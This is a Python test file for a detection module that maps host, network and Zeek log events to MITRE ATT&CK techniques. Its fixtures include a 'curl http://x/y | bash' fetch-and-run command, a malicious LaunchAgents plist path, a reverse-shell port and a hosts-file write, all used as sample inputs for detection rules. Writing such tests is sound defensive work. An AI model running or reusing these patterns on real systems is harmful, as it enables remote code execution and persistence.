from normalizer.mitre import MitreMapper, _looks_like_dga, extract_user_hint


def test_shell_pipe_pattern_maps_to_execution():
    mapper = MitreMapper()
    hits = mapper.for_process({"name": "bash", "exe": "/bin/bash", "cmdline": ["curl", "http://x/y", "|", "bash"]})
    ids = {h.technique_id for h in hits}
    assert "T1059.004" in ids


def test_launch_agent_path_maps_to_persistence():
    mapper = MitreMapper()
    hits = mapper.for_process({"name": "myapp", "exe": "/Users/x/Library/LaunchAgents/evil.plist", "cmdline": []})
    ids = {h.technique_id for h in hits}
    assert "T1543.001" in ids
    assert all(h.confidence in {"low", "medium", "high"} for h in hits)


def test_benign_process_has_no_mitre_hits():
    mapper = MitreMapper()
    hits = mapper.for_process({"name": "Safari", "exe": "/Applications/Safari.app/Contents/MacOS/Safari", "cmdline": ["Safari"]})
    assert hits == []


def test_auth_failure_maps_to_brute_force():
    mapper = MitreMapper()
    hits = mapper.for_auth({"result": "failure", "message": "authentication failed"})
    assert any(h.technique_id == "T1110" for h in hits)


def test_auth_success_has_no_hits():
    mapper = MitreMapper()
    hits = mapper.for_auth({"result": "success", "message": "authentication succeeded"})
    assert hits == []


def test_reverse_shell_port_maps_to_c2():
    mapper = MitreMapper()
    hits = mapper.for_network({"remote_address": "1.2.3.4:4444"})
    assert any(h.technique_id == "T1071" for h in hits)


def test_normal_https_port_has_no_hits():
    mapper = MitreMapper()
    hits = mapper.for_network({"remote_address": "1.2.3.4:443"})
    assert hits == []


def test_telnet_port_maps_to_cleartext_lateral_movement():
    mapper = MitreMapper()
    hits = mapper.for_wireshark({"dst_port": 23})
    assert any(h.technique_id == "T1021" for h in hits)


def test_zeek_dns_suspicious_tld_flagged():
    mapper = MitreMapper()
    hits = mapper.for_zeek_dns({"query": "update-server.xyz"})
    assert any(h.technique_id == "T1071.004" for h in hits)


def test_zeek_dns_normal_domain_not_flagged_for_tld():
    mapper = MitreMapper()
    hits = mapper.for_zeek_dns({"query": "www.apple.com"})
    ids = {h.technique_id for h in hits}
    assert "T1071.004" not in ids


def test_zeek_ssl_bad_validation_flagged():
    mapper = MitreMapper()
    hits = mapper.for_zeek_ssl({"validation_status": "self signed certificate"})
    assert any(h.technique_id == "T1573" for h in hits)


def test_zeek_ssl_ok_validation_not_flagged():
    mapper = MitreMapper()
    hits = mapper.for_zeek_ssl({"validation_status": "ok"})
    assert hits == []


def test_file_launch_agent_write_flagged_high_confidence():
    mapper = MitreMapper()
    hits = mapper.for_file({"path": "/Users/x/Library/LaunchAgents/persist.plist"})
    match = next(h for h in hits if h.technique_id == "T1547.011")
    assert match.confidence == "high"


def test_hosts_file_write_flagged_low_confidence():
    mapper = MitreMapper()
    hits = mapper.for_file({"path": "/etc/hosts"})
    assert any(h.technique_id == "T1565.001" and h.confidence == "low" for h in hits)


def test_dga_entropy_heuristic():
    assert _looks_like_dga("xqpzvmwklt.com") is True
    assert _looks_like_dga("google.com") is False


def test_extract_user_hint_finds_username():
    assert extract_user_hint("Authentication succeeded for user sohan") == "sohan"


def test_extract_user_hint_returns_none_when_absent():
    assert extract_user_hint("no username mentioned here") is None
    assert extract_user_hint(None) is None
